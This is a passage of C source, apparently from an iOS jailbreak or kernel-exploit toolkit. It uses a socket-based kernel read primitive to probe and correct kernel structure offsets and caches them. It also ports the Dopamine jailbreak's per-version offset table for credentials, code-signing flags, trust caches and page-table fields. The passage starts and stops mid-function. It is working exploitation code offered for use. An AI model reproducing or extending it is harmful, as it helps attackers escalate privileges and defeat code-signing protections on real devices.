            else { set->socket_last_pid = pid_off; fixed++; }
        }
    }

    // --- inpcb.socket ----------------------------------------------------
    {
        struct pcb_socket_ctx m;
        m.pcb = env->rw_socket_pcb;
        m.socket = env->rw_socket;
        uint64_t chosen = 0;
        if (pick_closest(&ctx, 0, 8, 0x90 / 8, set->inpcb_socket,
                         match_pcb_socket, &m, &chosen)) {
            if (chosen == set->inpcb_socket) ok++;
            else { set->inpcb_socket = chosen; fixed++; }
        }
    }

    // --- inpcb.list_next / inpcb.list_prev ------------------------------
    {
        uint64_t next = set->inpcb_list_next;
        uint64_t prev = set->inpcb_list_prev;
        uint64_t n = 0, p = 0;
        int have = 0;
        // XNU queue chains are adjacent pairs (next at ln, prev at ln+8), and the
        // peer of an inpcb list entry is another inpcb of the same zone, so its
        // head is verified the same way before anything deeper is read.
        // n is a peer inpcb reached through a candidate field of our own. Its head
        // is verified before any window is placed further in, and the search stops
        // at 0x60 because a 0x80 span claim is what bounds the window safely.
        if (probe_read64(&ctx, env->rw_socket_pcb + next, &n) == 0 &&
            is_kptr(n) && probe_trust_ptr(&ctx, n) == 0 &&
            prev + 8 <= 0x80 &&
            probe_read64(&ctx, n + prev, &p) == 0 &&
            p == env->rw_socket_pcb + next) {
            have = 1;
        }
        if (!have) {
            for (uint64_t ln = 0; ln < 0x60 && !have; ln += 8) {
                if (probe_read64(&ctx, env->rw_socket_pcb + ln, &n) != 0) continue;
                if (!is_kptr(n)) continue;
                if (probe_trust_ptr(&ctx, n) != 0) continue;
                for (uint64_t lp = ln + 8; lp + 8 <= 0x80; lp += 8) {
                    if (probe_read64(&ctx, n + lp, &p) != 0) continue;
                    if (p == env->rw_socket_pcb + ln) {
                        next = ln;
                        prev = lp;
                        have = 1;
                        break;
                    }
                }
            }
        }
        if (have) {
            if (next == set->inpcb_list_next) ok++;
            else { set->inpcb_list_next = next; fixed++; }
            if (prev == set->inpcb_list_prev) ok++;
            else { set->inpcb_list_prev = prev; fixed++; }
        }
    }

    // --- inpcb.icmp6filt -------------------------------------------------
    {
        uint64_t control_pcb = 0;
        if (probe_read64(&ctx, env->rw_socket_pcb + set->inpcb_list_next,
                         &control_pcb) == 0 && is_kptr(control_pcb)) {
            // Reached through the inpcb list links, which pick_closest just
            // verified as a mutual pair, so this is an inpcb of the same zone and
            // the same element size as our own.
            probe_add_span(&ctx, control_pcb, 0x280);
            struct filter_ctx m;
            m.control_pcb = control_pcb;
            m.rw_pcb = env->rw_socket_pcb;
            uint64_t chosen = 0;
            if (pick_closest(&ctx, 0x100, 8, (0x200 - 0x100) / 8,
                             set->inpcb_icmp6filt, match_icmp6filt, &m,
                             &chosen)) {
                uint64_t value = 0;
                uint64_t delta = chosen;
                if (probe_read64(&ctx, control_pcb + chosen, &value) == 0 &&
                    is_kptr(value) && value >= env->rw_socket_pcb) {
                    delta = value - env->rw_socket_pcb;
                }
                if (delta >= 0x100 && delta <= 0x200) {
                    if (delta == set->inpcb_icmp6filt) ok++;
                    else { set->inpcb_icmp6filt = delta; fixed++; }
                }
            }
        }
    }

    // --- socket.proto / protosw.input -----------------------------------
    {
        uint64_t protosw = 0;
        uint64_t proto_off = 0;
        int have_proto = 0;

        if (set->socket_proto &&
            probe_read64(&ctx, env->rw_socket + set->socket_proto,
                         &protosw) == 0 && is_kptr(protosw)) {
            uint64_t input = 0;
            probe_trust_ptr(&ctx, protosw);
            if (probe_read64(&ctx, protosw + set->protosw_input,
                             &input) == 0 && in_kernel_range(&ctx, input)) {
                proto_off = set->socket_proto;
                have_proto = 1;
            }
        }
        if (!have_proto) {
            struct kptr_at_ctx km;
            km.base = env->rw_socket;
            km.must_be_text = 0;
            uint64_t chosen = 0;
            if (pick_closest(&ctx, 0, 8, 0x300 / 8, set->socket_proto,
                             match_kptr_at, &km, &chosen)) {
                proto_off = chosen;
                if (probe_read64(&ctx, env->rw_socket + proto_off,
                                 &protosw) == 0 && is_kptr(protosw)) {
                    have_proto = 1;
                }
            }
        }
        if (have_proto) {
            if (proto_off == set->socket_proto) ok++;
            else { set->socket_proto = proto_off; fixed++; }

            struct protosw_text_ctx tm;
            tm.ctx = &ctx;
            tm.protosw = protosw;
            probe_trust_ptr(&ctx, protosw);
            uint64_t input_off = 0;
            if (pick_closest(&ctx, 0, 4, 0x40 / 4, set->protosw_input,
                             match_protosw_text, &tm, &input_off)) {
                if (input_off == set->protosw_input) ok++;
                else { set->protosw_input = input_off; fixed++; }
            }
        }
    }

    // --- inpcb.pcbinfo / inpcbinfo.ipi_zone / kt_zv_zv_name -------------
    probe_pcbinfo_chain(&ctx, set, &ok, &fixed);

    // --- proc chain ------------------------------------------------------
    discover_chain(&ctx, set, runtime, &ok, &fixed, report, report_size);

    report_append(report, report_size,
                  "offset probe: %u confirmed, %u corrected, %u kernel reads\n",
                  ok, fixed, ctx.reads);    if (ctx.refusals) {
        report_append(report, report_size,
                      "offset probe: %u read candidates refused because the span "
                      "that would carry their 32-byte window is unproven; those "
                      "fields keep their table values, which is the safe outcome.\n",
                      ctx.refusals);
    }

    if (confirmed) *confirmed = ok;
    if (corrected) *corrected = fixed;
    return 0;
}

// ---------------------------------------------------------------------------
// Cache
// ---------------------------------------------------------------------------

#if defined(__APPLE__)

static int cache_path(char *buffer, size_t buffer_size,
                      const sword_offset_env_t *env)
{
    char tmp[1024];
    if (confstr(_CS_DARWIN_USER_TEMP_DIR, tmp, sizeof(tmp)) == 0) return -1;
    snprintf(buffer, buffer_size, "%s/sword_offsets_%s_%u.%u.%u_%s.txt",
             tmp, env->machine[0] ? env->machine : "device",
             env->darwin_major, env->darwin_minor, env->darwin_patch,
             env->is_arm64e ? "arm64e" : "arm64");
    return 0;
}

static int parse_u64(const char *text, uint64_t *out)
{
    if (!text || !out) return -1;
    char *end = NULL;
    unsigned long long value = strtoull(text, &end, 0);
    if (end == text) return -1;
    *out = (uint64_t)value;
    return 0;
}

int sword_offsets_cache_store(const sword_offset_env_t *env,
                              const sword_offset_set_t *set)
{
    if (!env || !set) return -1;
    char path[1200];
    if (cache_path(path, sizeof(path), env) != 0) return -1;
    FILE *fp = fopen(path, "w");
    if (!fp) return -1;
    fprintf(fp, "magic=sword-offsets-v1\n");
    fprintf(fp, "inpcb_list_next=%#llx\n", (unsigned long long)set->inpcb_list_next);
    fprintf(fp, "inpcb_list_prev=%#llx\n", (unsigned long long)set->inpcb_list_prev);
    fprintf(fp, "inpcb_pcbinfo=%#llx\n", (unsigned long long)set->inpcb_pcbinfo);
    fprintf(fp, "inpcb_socket=%#llx\n", (unsigned long long)set->inpcb_socket);
    fprintf(fp, "inpcb_icmp6filt=%#llx\n", (unsigned long long)set->inpcb_icmp6filt);
    fprintf(fp, "inpcbinfo_ipi_zone=%#llx\n", (unsigned long long)set->inpcbinfo_ipi_zone);
    fprintf(fp, "kt_zv_zv_name=%#llx\n", (unsigned long long)set->kalloc_type_view_kt_zv_zv_name);
    fprintf(fp, "socket_proto=%#llx\n", (unsigned long long)set->socket_proto);
    fprintf(fp, "socket_usecount=%#llx\n", (unsigned long long)set->socket_usecount);
    fprintf(fp, "socket_cred=%#llx\n", (unsigned long long)set->socket_cred);
    fprintf(fp, "socket_last_pid=%#llx\n", (unsigned long long)set->socket_last_pid);
    fprintf(fp, "socket_background_thread=%#llx\n", (unsigned long long)set->socket_background_thread);
    fprintf(fp, "protosw_input=%#llx\n", (unsigned long long)set->protosw_input);
    fprintf(fp, "thread_ro=%#llx\n", (unsigned long long)set->thread_ro);
    fprintf(fp, "thread_ro_proc=%#llx\n", (unsigned long long)set->thread_ro_proc);
    fprintf(fp, "proc_pid=%#llx\n", (unsigned long long)set->proc_pid);
    fprintf(fp, "proc_svuid=%#llx\n", (unsigned long long)set->proc_svuid);
    fprintf(fp, "proc_svgid=%#llx\n", (unsigned long long)set->proc_svgid);
    fprintf(fp, "proc_flag=%#llx\n", (unsigned long long)set->proc_flag);
    fprintf(fp, "proc_ro=%#llx\n", (unsigned long long)set->proc_ro);
    fprintf(fp, "proc_ro_ucred=%#llx\n", (unsigned long long)set->proc_ro_ucred);
    fprintf(fp, "proc_ro_csflags=%#llx\n", (unsigned long long)set->proc_ro_csflags);
    fclose(fp);
    return 0;
}

int sword_offsets_cache_load(const sword_offset_env_t *env,
                             sword_offset_set_t *set, int *cache_hit,
                             char *reason, size_t reason_size)
{
    if (reason && reason_size) reason[0] = '\0';
    if (cache_hit) *cache_hit = 0;
    if (!env || !set) return -1;
    char path[1200];
    if (cache_path(path, sizeof(path), env) != 0) return -1;
    FILE *fp = fopen(path, "r");
    if (!fp) {
        if (reason && reason_size) snprintf(reason, reason_size, "no cache file");
        return -1;
    }

    char line[256];
    int magic_ok = 0;
    sword_offset_set_t parsed;
    memset(&parsed, 0, sizeof(parsed));
    while (fgets(line, sizeof(line), fp)) {
        char *eq = strchr(line, '=');
        if (!eq) continue;
        *eq = '\0';
        char *key = line;
        char *value = eq + 1;
        char *nl = strchr(value, '\n');
        if (nl) *nl = '\0';
        if (strcmp(key, "magic") == 0) {
            if (strncmp(value, "sword-offsets-v1", 16) == 0) magic_ok = 1;
            continue;
        }
        uint64_t v = 0;
        if (parse_u64(value, &v) != 0) continue;
        if (strcmp(key, "inpcb_list_next") == 0) parsed.inpcb_list_next = v;
        else if (strcmp(key, "inpcb_list_prev") == 0) parsed.inpcb_list_prev = v;
        else if (strcmp(key, "inpcb_pcbinfo") == 0) parsed.inpcb_pcbinfo = v;
        else if (strcmp(key, "inpcb_socket") == 0) parsed.inpcb_socket = v;
        else if (strcmp(key, "inpcb_icmp6filt") == 0) parsed.inpcb_icmp6filt = v;
        else if (strcmp(key, "inpcbinfo_ipi_zone") == 0) parsed.inpcbinfo_ipi_zone = v;
        else if (strcmp(key, "kt_zv_zv_name") == 0) parsed.kalloc_type_view_kt_zv_zv_name = v;
        else if (strcmp(key, "socket_proto") == 0) parsed.socket_proto = v;
        else if (strcmp(key, "socket_usecount") == 0) parsed.socket_usecount = v;
        else if (strcmp(key, "socket_cred") == 0) parsed.socket_cred = v;
        else if (strcmp(key, "socket_last_pid") == 0) parsed.socket_last_pid = v;
        else if (strcmp(key, "socket_background_thread") == 0) parsed.socket_background_thread = v;
        else if (strcmp(key, "protosw_input") == 0) parsed.protosw_input = v;
        else if (strcmp(key, "thread_ro") == 0) parsed.thread_ro = v;
        else if (strcmp(key, "thread_ro_proc") == 0) parsed.thread_ro_proc = v;
        else if (strcmp(key, "proc_pid") == 0) parsed.proc_pid = v;
        else if (strcmp(key, "proc_svuid") == 0) parsed.proc_svuid = v;
        else if (strcmp(key, "proc_svgid") == 0) parsed.proc_svgid = v;
        else if (strcmp(key, "proc_flag") == 0) parsed.proc_flag = v;
        else if (strcmp(key, "proc_ro") == 0) parsed.proc_ro = v;
        else if (strcmp(key, "proc_ro_ucred") == 0) parsed.proc_ro_ucred = v;
        else if (strcmp(key, "proc_ro_csflags") == 0) parsed.proc_ro_csflags = v;
    }
    fclose(fp);

    if (!magic_ok) {
        if (reason && reason_size) snprintf(reason, reason_size, "cache magic mismatch");
        return -1;
    }
    *set = parsed;
    if (cache_hit) *cache_hit = 1;
    if (reason && reason_size) snprintf(reason, reason_size, "cache hit");
    return 0;
}

#else // !__APPLE__

int sword_offsets_cache_store(const sword_offset_env_t *env,
                              const sword_offset_set_t *set)
{
    (void)env;
    (void)set;
    return -1;
}

int sword_offsets_cache_load(const sword_offset_env_t *env,
                             sword_offset_set_t *set, int *cache_hit,
                             char *reason, size_t reason_size)
{
    (void)env;
    (void)set;
    if (cache_hit) *cache_hit = 0;
    if (reason && reason_size) snprintf(reason, reason_size, "cache unavailable");
    return -1;
}

#endif

// ---------------------------------------------------------------------------
// Dopamine jbinfo_initialize_hardcoded_offsets() port
//
// Faithful translation of Dopamine's info.c table: every assignment and every
// Darwin-version gate is reproduced in the same order. The gates compare the
// parsed Darwin tuple numerically, which matches Dopamine's lexicographic
// string comparisons on well-formed releases. `ctx->has_sptm` replaces
// ksymbol(SPTMArgs) != 0, and the taskJitbox/pmap adjusts fold in the CPU
// family and kernel_el inputs exactly as Dopamine computes them.
// ---------------------------------------------------------------------------

void sword_offsets_set_defaults(sword_system_info_t *info,
                                const sword_offset_defaults_ctx_t *ctx)
{
    const uint32_t M = ctx->darwin_major;
    const uint32_t m = ctx->darwin_minor;
    const uint32_t p = ctx->darwin_patch;
    const int isArm64e = ctx->is_arm64e;
    const int hasSPTM = ctx->has_sptm;
    const int hasJitbox = ctx->has_jitbox;
    const uint32_t taskJitboxAdjust =
        hasJitbox ? (M >= 22 ? (M >= 24 && m >= 4 ? 0x20 : 0x18) : 0x10)
                  : 0;
    const uint32_t pmapEl2Adjust = (ctx->kernel_el == 2) ? 8 : 0;
    const int pmapA11Adjust =
        ctx->is_a11 ? (M >= 21 ? (M >= 22 ? 2 : 1) : 0) : 0;
    const int pmapA13A14TXMiOS27Adjust =
        (ctx->is_a13_a14 && M >= 27) ? -8 : 0;

    // kernelConstant
    info->kernelConstant.PVH_TYPE_MASK  = 0x3;
    info->kernelConstant.PVH_HIGH_FLAGS = 0x7F40000000000000ULL;
    info->kernelConstant.VM_PAGE_PACKED_PTR_SHIFT = 6;
    info->kernelConstant.VM_PAGE_PACKED_PTR_BASE  = 0xFFFFFFE000000000ULL;
    info->kernelConstant.TFRO_PLATFORM = 0x400;
    info->kernelConstant.TFRO_HARDENED = 0x0;

    // IOSurface / IOMachPort
    info->kernelStruct.IOSurface.memoryDescriptor = 0x38;
    info->kernelStruct.IOMachPort.object = 0;

    // proc
    info->kernelStruct.proc.list_next =  0x0;
    info->kernelStruct.proc.list_prev =  0x8;
    info->kernelStruct.proc.task      = 0x10;
    info->kernelStruct.proc.pptr      = 0x18;
    info->kernelStruct.proc.pid       = 0x68;

    // filedesc / fileproc / fileglob / vnode / ubc_info / cs_blob
    info->kernelStruct.filedesc.ofiles_start = 0x20;
    info->kernelStruct.fileproc.glob = 0x10;
    info->kernelStruct.fileglob.data = 0x38;
    info->kernelStruct.vnode.un = 0x78;
    info->kernelStruct.ubc_info.cs_blobs = 0x50;
    info->kernelStruct.cs_blob.next        = 0x0;
    info->kernelStruct.cs_blob.cpu_type    = 0x8;
    info->kernelStruct.cs_blob.cpu_subtype = 0xc;
    info->kernelStruct.cs_blob.base_offset = 0x18;

    // task
    info->kernelStruct.task.map     = 0x28;
    info->kernelStruct.task.threads = 0x60;

    // ipc_space / ipc_entry
    info->kernelStruct.ipc_space.table          = 0x20;
    info->kernelStruct.ipc_space.table_uses_smr = false;
    info->kernelStruct.ipc_entry.object      = 0x0;
    info->kernelStruct.ipc_entry.struct_size = 0x18;

    // vm_map
    info->kernelStruct.vm_map.hdr = 0x10;

    // pmap
    info->kernelStruct.pmap.tte  = 0x0;
    info->kernelStruct.pmap.ttep = 0x8;
    if (isArm64e) {
        info->kernelStruct.pmap.pmap_cs_main = 0x90;
        info->kernelStruct.pmap.sw_asid      = 0xBE + pmapEl2Adjust;
        info->kernelStruct.pmap.wx_allowed   = 0xC2 + pmapEl2Adjust;
        info->kernelStruct.pmap.type         = 0xC8 + pmapEl2Adjust;
    } else {
        info->kernelStruct.pmap.sw_asid    = 0x96;
        info->kernelStruct.pmap.wx_allowed = 0;
        info->kernelStruct.pmap.type       = 0x9c + pmapA11Adjust;
    }

    // pmap_cs_region / pmap_cs_code_directory (arm64e only)
    if (isArm64e) {
        info->kernelStruct.pmap_cs_region.pmap_cs_region_next = 0x0;
        info->kernelStruct.pmap_cs_region.cd_entry            = 0x28;
        info->kernelStruct.pmap_cs_code_directory.pmap_cs_code_directory_next = 0x0;
        info->kernelStruct.pmap_cs_code_directory.main_binary                 = 0x50;
        info->kernelStruct.pmap_cs_code_directory.trust                       = 0x9C;
    }

    // pt_desc (PT_INDEX_MAX is a kernelConstant seeded separately)
    info->kernelStruct.pt_desc.pmap     = 0x10;
    info->kernelStruct.pt_desc.va       = 0x18;
    info->kernelStruct.pt_desc.ptd_info = info->kernelStruct.pt_desc.va +
        (info->kernelConstant.PT_INDEX_MAX * sizeof(uint64_t));

    // vm_map_header / vm_map_entry (pre-26.4 layout)
    info->kernelStruct.vm_map_header.last       = 0x0;
    info->kernelStruct.vm_map_header.first      = 0x8;
    info->kernelStruct.vm_map_header.min_offset = 0x10;
    info->kernelStruct.vm_map_header.max_offset = 0x18;
    info->kernelStruct.vm_map_header.nentries   = 0x20;
    info->kernelStruct.vm_map_entry.prev          = 0x0;
    info->kernelStruct.vm_map_entry.next          = 0x8;
    info->kernelStruct.vm_map_entry.start         = 0x10;
    info->kernelStruct.vm_map_entry.end           = 0x18;
    info->kernelStruct.vm_map_entry.flags         = 0x48;
    info->kernelStruct.vm_map_entry.flags_prot    = 7;
    info->kernelStruct.vm_map_entry.flags_maxprot = 11;

    // ucred / RBLink
    info->kernelStruct.ucred.rw    = 0x0;
    info->kernelStruct.ucred.ref   = 0x10;
    info->kernelStruct.ucred.uid   = 0x18 +  0x0;
    info->kernelStruct.ucred.ruid  = 0x18 +  0x4;
    info->kernelStruct.ucred.svuid = 0x18 +  0x8;
    info->kernelStruct.ucred.groups = 0x18 + 0x10;
    info->kernelStruct.ucred.rgid  = 0x18 + 0x50;
    info->kernelStruct.ucred.svgid = 0x18 + 0x54;
    info->kernelStruct.ucred.label = 0x78;
    info->kernelStruct.RBLink.rbe_left   = 0x0;
    info->kernelStruct.RBLink.rbe_right  = 0x8;
    info->kernelStruct.RBLink.rbe_parent = 0x10;

    if (M >= 21) { // iOS 15+
        // proc
        info->kernelStruct.proc.svuid   =  0x3C;
        info->kernelStruct.proc.svgid   =  0x40;
        info->kernelStruct.proc.ucred   =  0xD8;
        info->kernelStruct.proc.fd      =  0xE0;
        info->kernelStruct.proc.flag    = 0x1BC;
        info->kernelStruct.proc.textvp  = 0x2A8;
        info->kernelStruct.proc.csflags = 0x300;

        // task
        if (isArm64e) {
            info->kernelStruct.task.task_can_transfer_memory_ownership =
                0x5B0 + taskJitboxAdjust;
        } else {
            info->kernelStruct.task.task_can_transfer_memory_ownership = 0x590;
        }

        // ipc_port / vm_map / trustcache
        info->kernelStruct.ipc_port.kobject = 0x58;
        info->kernelStruct.vm_map.flags    = 0x11C;
        info->kernelStruct.trustcache.nextptr        =  0x0;
        info->kernelStruct.trustcache.fileptr        =  0x8;
        info->kernelStruct.trustcache.struct_size    = 0x10;

        // inpcb / inpcbinfo / kalloc_type_view / socket / protosw
        info->kernelStruct.inpcb.list_next = 0x20;
        info->kernelStruct.inpcb.list_prev = 0x28;
        info->kernelStruct.inpcb.pcbinfo  = 0x38;
        info->kernelStruct.inpcb.socket   = 0x40;
        info->kernelStruct.inpcb.icmp6filt = 0x138 + 0x18;
        info->kernelStruct.inpcb.chksum  = 0x158;
        info->kernelStruct.inpcbinfo.ipi_zone = 0x68;
        info->kernelStruct.kalloc_type_view.kt_zv_zv_name = 0x10;
        info->kernelStruct.socket.proto    = 0x18;
        info->kernelStruct.socket.usecount = 0x228;
        info->kernelStruct.protosw.input  = 0x28;

        if (M > 21 || (M == 21 && (m > 1 || (m == 1 && p >= 2)))) { // iOS 15.2+
            // proc
            info->kernelStruct.proc.ucred   =   0x0; // Moved to proc_ro
            info->kernelStruct.proc.csflags =   0x0; // Moved to proc_ro
            info->kernelStruct.proc.proc_ro =  0x20;
            info->kernelStruct.proc.svuid   =  0x44;
            info->kernelStruct.proc.svgid   =  0x48;
            info->kernelStruct.proc.fd      =  0xD8;
            info->kernelStruct.proc.flag    = 0x264;
            info->kernelStruct.proc.textvp  = 0x358;

            // proc_ro
            info->kernelStruct.proc_ro.exists      = true;
            info->kernelStruct.proc_ro.csflags     = 0x1C;
            info->kernelStruct.proc_ro.ucred       = 0x20;
            info->kernelStruct.proc_ro.task_tokens = 0x40;

            // cs_blob
            info->kernelStruct.cs_blob.cpu_type    = 0x18;
            info->kernelStruct.cs_blob.cpu_subtype = 0x1c;
            info->kernelStruct.cs_blob.base_offset = 0x28;

            // task_token_ro_data / ucred_rw
            info->kernelStruct.task_token_ro_data.audit_token = 0x8;
            info->kernelStruct.ucred_rw.exists = true;
            info->kernelStruct.ucred_rw.weak_ref = 0x18;

            // task
            if (isArm64e) {
                info->kernelStruct.task.task_can_transfer_memory_ownership =
                    0x580 + taskJitboxAdjust;
            } else {
                info->kernelStruct.task.task_can_transfer_memory_ownership = 0x560;
            }

            if (M > 21 || (M == 21 && m >= 4)) { // iOS 15.4+
                // proc
                info->kernelStruct.proc.textvp = 0x350;

                // vm_map
                info->kernelStruct.vm_map.flags = 0x94;

                // ipc_port
                info->kernelStruct.ipc_port.kobject = 0x48;

                if (M >= 22) { // iOS 16+
                    info->kernelConstant.smrBase = 3;

                    // proc
                    info->kernelStruct.proc.task    =   0x0; // task = proc + sizeof(proc)
                    info->kernelStruct.proc.pptr    =  0x10;
                    info->kernelStruct.proc.proc_ro =  0x18;
                    info->kernelStruct.proc.svuid   =  0x3C;
                    info->kernelStruct.proc.svgid   =  0x40;
                    info->kernelStruct.proc.pid     =  0x60;
                    info->kernelStruct.proc.fd      =  0xD0;
                    info->kernelStruct.proc.flag    = 0x25C;
                    info->kernelStruct.proc.textvp  = 0x350;

                    // proc_ro
                    info->kernelStruct.proc_ro.syscall_filter_mask   = 0x28;
                    info->kernelStruct.proc_ro.mach_trap_filter_mask = 0x68;
                    info->kernelStruct.proc_ro.mach_kobj_filter_mask = 0x70;

                    // filedesc / socket
                    info->kernelStruct.filedesc.ofiles_start = 0x28;
                    info->kernelStruct.socket.usecount = 0x22c;

                    // task
                    if (isArm64e) {
                        info->kernelStruct.task.task_can_transfer_memory_ownership =
                            0x548 + taskJitboxAdjust;
                        info->kernelStruct.task.flags = 0x3b8 + taskJitboxAdjust;
                    } else {
                        info->kernelStruct.task.task_can_transfer_memory_ownership = 0x528;
                        info->kernelStruct.task.flags = 0x3a0;
                    }

                    // vm_map / vm_map_entry
                    info->kernelStruct.vm_map.flags = 0xB4;
                    info->kernelStruct.vm_map_entry.flags_xnu_user_debug = 28;

                    // ucred_rw
                    info->kernelStruct.ucred_rw.weak_ref = 0x0;

                    // trustcache (iOS 16 layout)
                    info->kernelStruct.trustcache.nextptr        = 0x0;
                    info->kernelStruct.trustcache.prevptr        = 0x8;
                    info->kernelStruct.trustcache.type           = 0x10;
                    info->kernelStruct.trustcache.size           = 0x18;
                    info->kernelStruct.trustcache.fileptr        = 0x20;
                    info->kernelStruct.trustcache.struct_size    = 0x28;

                    // pmap
                    if (isArm64e) {
                        info->kernelStruct.pmap.sw_asid    = 0xB6 + pmapEl2Adjust;
                        info->kernelStruct.pmap.wx_allowed = 0xBA + pmapEl2Adjust;
                        info->kernelStruct.pmap.type       = 0xC0 + pmapEl2Adjust;
                    } else {
                        info->kernelStruct.pmap.sw_asid    = 0x8e;
                        info->kernelStruct.pmap.wx_allowed = 0;
                        info->kernelStruct.pmap.type       = 0x94 + pmapA11Adjust;
                    }

                    // pmap_cs_code_directory (iOS 16+ arm64e)
                    if (isArm64e) {
                        info->kernelStruct.pmap_cs_code_directory.main_binary = 0x190;
                        info->kernelStruct.pmap_cs_code_directory.trust       = 0x1DC;
                    }

                    // iOS 16.1+ (xnu 8792.42+): ipc_space uses SMR table
                    if (M > 22 || (M == 22 && m >= 1)) {
                        info->kernelStruct.ipc_space.table_uses_smr = true;
                    }
                    // proc_ro.t_flags_ro
                    info->kernelStruct.proc_ro.t_flags_ro = 0x78;

                    if (M > 22 || (M == 22 && m >= 3)) { // iOS 16.3+
                        info->kernelConstant.smrBase = 2;
                        info->kernelConstant.VM_PAGE_PACKED_PTR_BASE =
                            0xFFFFFFDC00000000ULL;

                        if (M > 22 || (M == 22 && m >= 4)) { // iOS 16.4+
                            info->kernelStruct.proc.flag   = 0x454;
                            info->kernelStruct.proc.textvp = 0x548;

                            if (isArm64e) {
                                info->kernelStruct.pmap_cs_code_directory.trust = 0x1EC;
                            }

                            if (M == 22 && m == 4) { // iOS 16.4 ONLY
                                // 16.4 beta 1-3 use the old proc struct
                                if (ctx->proc_struct_size != 0x730) {
                                    info->kernelStruct.proc.flag    = 0x25C;
                                    info->kernelStruct.proc.textvp  = 0x350;
                                }
                            }
                        }

                        if (M >= 23) { // iOS 17+
                            if (hasSPTM) {
                                info->kernelConstant.PVH_HIGH_FLAGS =
                                    0x7400000000000000ULL;

                                info->kernelStruct.sptm_frame.type           = 0x2;
                                info->kernelStruct.sptm_frame.level          = 0x4;
                                info->kernelStruct.sptm_frame.nested_refcnt  = 0x6;
                                info->kernelStruct.sptm_frame.mapping_refcnt = 0x8;

                                info->kernelStruct.pt_desc.pmap = 0x0;
                                info->kernelStruct.pt_desc.va   = 0x8;

                                info->kernelStruct.TXMAddressSpace.allowsInvalidCode = 0x20;
                                info->kernelStruct.TXMAddressSpace.codeRegions       = 0x30;

                                info->kernelStruct.TXMCodeRegion.active        = 0x11;
                                info->kernelStruct.TXMCodeRegion.type          = 0x12;
                                info->kernelStruct.TXMCodeRegion.nestedSpace   = 0x18;
                                info->kernelStruct.TXMCodeRegion.codeSignature = 0x20;
                                info->kernelStruct.TXMCodeRegion.startAddr     = 0x28;
                                info->kernelStruct.TXMCodeRegion.endAddr       = 0x30;
                                info->kernelStruct.TXMCodeRegion.RBLink        = 0x38;

                                info->kernelStruct.pmap.sw_asid           = 0;
                                info->kernelStruct.pmap.txm_address_space = 0xB0;
                                info->kernelStruct.pmap.asid              = 0x90;
                                info->kernelStruct.pmap.type              = 0x9C;
                            } else {
                                info->kernelStruct.pmap.sw_asid    = 0xBE + pmapEl2Adjust;
                                info->kernelStruct.pmap.wx_allowed = 0xC2 + pmapEl2Adjust;
                                info->kernelStruct.pmap.type       = 0xC9 + pmapEl2Adjust;
                            }

                            // IOSurface / IOMachPort / vm_map / ucred_rw
                            info->kernelStruct.IOSurface.memoryDescriptor = 0x40;
                            info->kernelStruct.IOMachPort.object = 0x30;
                            info->kernelStruct.vm_map.flags = 0xC8;
                            info->kernelStruct.ucred_rw.weak_ref = 0x0;

                            if (M > 23 || (M == 23 && m >= 1)) { // iOS 17.1+
                                info->kernelStruct.inpcb.icmp6filt = 0x148;
                                info->kernelStruct.inpcb.chksum     = 0x150;
                                info->kernelStruct.socket.usecount = 0x24c;

                                if (M > 23 || (M == 23 && m >= 4)) { // iOS 17.4+
                                    info->kernelConstant.TFRO_HARDENED = 0x100;

                                    info->kernelStruct.IOSurface.memoryDescriptor = 0x30;
                                    info->kernelStruct.socket.proto    = 0x20;
                                    info->kernelStruct.socket.usecount = 0x254;

                                    if (hasSPTM) {
                                        info->kernelConstant.PVH_HIGH_FLAGS =
                                            0x7440000000000000ULL;
                                    }

                                    if (M >= 24) { // iOS 18+
                                        if (hasSPTM) {
                                            info->kernelStruct.pmap.txm_address_space = 0xA8;
                                            info->kernelStruct.pmap.asid              = 0x88;
                                            info->kernelStruct.pmap.type              = 0x94;
                                        } else {
                                            info->kernelConstant.PVH_HIGH_FLAGS =
                                                0x7F10000000000000ULL;
                                        }

                                        info->kernelStruct.vm_map.flags = 0xD8;

                                        // task
                                        if (isArm64e) {
                                            info->kernelStruct.task.task_can_transfer_memory_ownership =
                                                0x568 + taskJitboxAdjust;
                                        } else {
                                            info->kernelStruct.task.task_can_transfer_memory_ownership = 0x548;
                                        }

                                        // iOS 18.1+ (beta 5+): trustcache layout
                                        if (M > 24 || (M == 24 && m >= 1)) {
                                            info->kernelStruct.trustcache.size        = 0x0;
                                            info->kernelStruct.trustcache.fileptr     = 0x18;
                                            info->kernelStruct.trustcache.struct_size = 0x28;

                                            // iOS 18.4+
                                            if (M > 24 || (M == 24 && m >= 4)) {
                                                if (hasSPTM) {
                                                    info->kernelConstant.PVH_HIGH_FLAGS =
                                                        0x74C0000000000000ULL;
                                                } else {
                                                    info->kernelConstant.PVH_HIGH_FLAGS =
                                                        0x7F90000000000000ULL;
                                                }

                                                // task
                                                if (isArm64e) {
                                                    info->kernelStruct.task.task_can_transfer_memory_ownership =
                                                        0x588 + taskJitboxAdjust;
                                                } else {
                                                    info->kernelStruct.task.task_can_transfer_memory_ownership = 0x568;
                                                }

                                                // trustcache.prevptr removed
                                                info->kernelStruct.trustcache.prevptr = 0x0;

                                                // sptm_frame_type_descriptor
                                                info->kernelStruct.sptm_frame_type_descriptor.type = 0x1;

                                                // proc
                                                info->kernelStruct.proc.svuid  = 0x38;
                                                info->kernelStruct.proc.svgid  = 0x3C;

                                                // proc_ro: p_orig_ppid inserted before ucred
                                                info->kernelStruct.proc_ro.csflags               += 0x8;
                                                info->kernelStruct.proc_ro.ucred                 += 0x8;
                                                info->kernelStruct.proc_ro.syscall_filter_mask   += 0x8;
                                                info->kernelStruct.proc_ro.mach_trap_filter_mask += 0x8;
                                                info->kernelStruct.proc_ro.mach_kobj_filter_mask += 0x8;
                                                info->kernelStruct.proc_ro.t_flags_ro            += 0x8;
                                                info->kernelStruct.proc_ro.task_tokens           += 0x8;

                                                if (M >= 25) { // iOS 26.0+
                                                    info->kernelConstant.TFRO_HARDENED = 0x0;
                                                    info->kernelConstant.TFRO_PLATFORM = 0x80;

                                                    // socket
                                                    info->kernelStruct.socket.usecount = 0x23c;

                                                    // task
                                                    info->kernelStruct.task.task_can_transfer_memory_ownership =
                                                        0x560 + taskJitboxAdjust;

                                                    if (hasSPTM) {
                                                        // pmap
                                                        info->kernelStruct.pmap.txm_address_space = 0x98;

                                                        // TXMAddressSpace
                                                        info->kernelStruct.TXMAddressSpace.codeRegions       = 0x28;
                                                        info->kernelStruct.TXMAddressSpace.allowsInvalidCode = 0x30;
                                                    } else {
                                                        info->kernelConstant.PVH_HIGH_FLAGS =
                                                            0x7FC0000000000000ULL;
                                                    }

                                                    // ipc_space / ipc_port / vm_map_entry / IOMachPort
